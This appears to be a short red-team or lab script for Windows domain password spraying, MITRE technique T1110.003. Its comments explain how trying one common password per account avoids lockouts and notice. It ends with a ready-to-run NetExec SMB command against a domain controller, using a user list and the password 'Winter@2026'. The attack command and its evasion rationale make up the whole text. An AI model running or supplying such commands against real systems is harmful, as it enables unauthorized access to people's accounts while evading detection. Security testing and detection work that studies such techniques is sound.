# Attack 1: Password spraying (T1110.003)
# Tries one common password on every account. With a single try each, no account gets
# locked and no single person notices anything. Windows waits about two seconds after each
# wrong password, so this takes a while.
set -x
nxc smb dc01.corp.internal -u users.txt -p 'Winter@2026' --continue-on-success --smb-timeout 10
